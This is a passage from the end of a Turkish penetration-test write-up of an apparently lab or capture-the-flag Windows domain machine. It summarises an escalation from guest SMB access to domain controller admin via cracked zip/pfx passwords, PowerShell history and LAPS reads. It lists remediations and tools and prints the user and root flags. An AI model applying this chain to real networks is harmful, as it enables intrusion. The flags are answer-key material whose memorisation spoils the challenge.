| 6 | LAPS parolası ile oturum | DC01 üzerinde fiilen tam yönetici kontrolü (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (guest SMB erişimi) düşük kritiklikte görünse de, birikimli olarak **Domain Controller'da tam yönetici erişimine** kadar ilerlemiştir. Bu, "düşük/orta" bulguların bir araya geldiğinde "kritik" bir sonuca dönüşebileceğinin klasik bir örneğidir.

---

## 6. Remediation / Mitigation Önerileri

1. **SMB Paylaşım İzinleri:** `Shares` gibi paylaşımlarda `Everyone`/`Guest` için okuma yetkisi kaldırılmalı; en az ayrıcalık prensibiyle sadece ihtiyacı olan güvenlik gruplarına erişim verilmeli.
2. **Kimlik Bilgisi Yönetimi:** Sertifika/parola içeren yedek dosyaları (.pfx, .zip) asla paylaşılan, genel erişime açık dizinlerde tutulmamalı; bir secrets management çözümü (Azure Key Vault, HashiCorp Vault vb.) kullanılmalı.
3. **Güçlü Parola Politikası:** Hem zip hem pfx parolaları `rockyou.txt` ile saniyeler içinde kırıldı — şifreleme anahtarları/parolaları için minimum entropi ve uzunluk zorunlu kılınmalı.
4. **PowerShell Geçmişi Temizliği / Güvenli Kimlik Bilgisi Kullanımı:** Parolalar asla komut satırına açık yazılmamalı; `Get-Credential` ile interaktif girilmeli veya Credential Manager/Vault kullanılmalı. `ConsoleHost_history.txt` dosyaları düzenli olarak denetlenmeli ve hassas veri varsa temizlenmeli.
5. **LAPS_Readers Grup Üyeliği Sınırlandırması:** `ms-mcs-admpwd` okuma yetkisi sadece gerçekten ihtiyaç duyan, az sayıdaki yönetici/helpdesk hesabına verilmeli; servis hesapları bu gruba üye yapılmamalı.
6. **LAPS → Windows LAPS Geçişi:** Legacy LAPS yerine, `ms-LAPS-Password` attribute'unu şifreli saklayan ve daha granüler RBAC sunan **Windows LAPS**'e geçilmesi önerilir.
7. **Alarm/İzleme:** `ms-mcs-admpwd` attribute'una yapılan okuma işlemleri için SACL denetimi (auditing) açılmalı; anormal okuma paternleri SIEM üzerinden alarm üretmeli.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `zip2john`, `pfx2john.py`, `john (JtR)`, `openssl`, `evil-winrm`

### B. Flags

**User Flag:** `4902a434273ebec16ff04beb03c33bf4`
**Root Flag:** `1d1a4ede0208119a5baf51985b7a4a17`
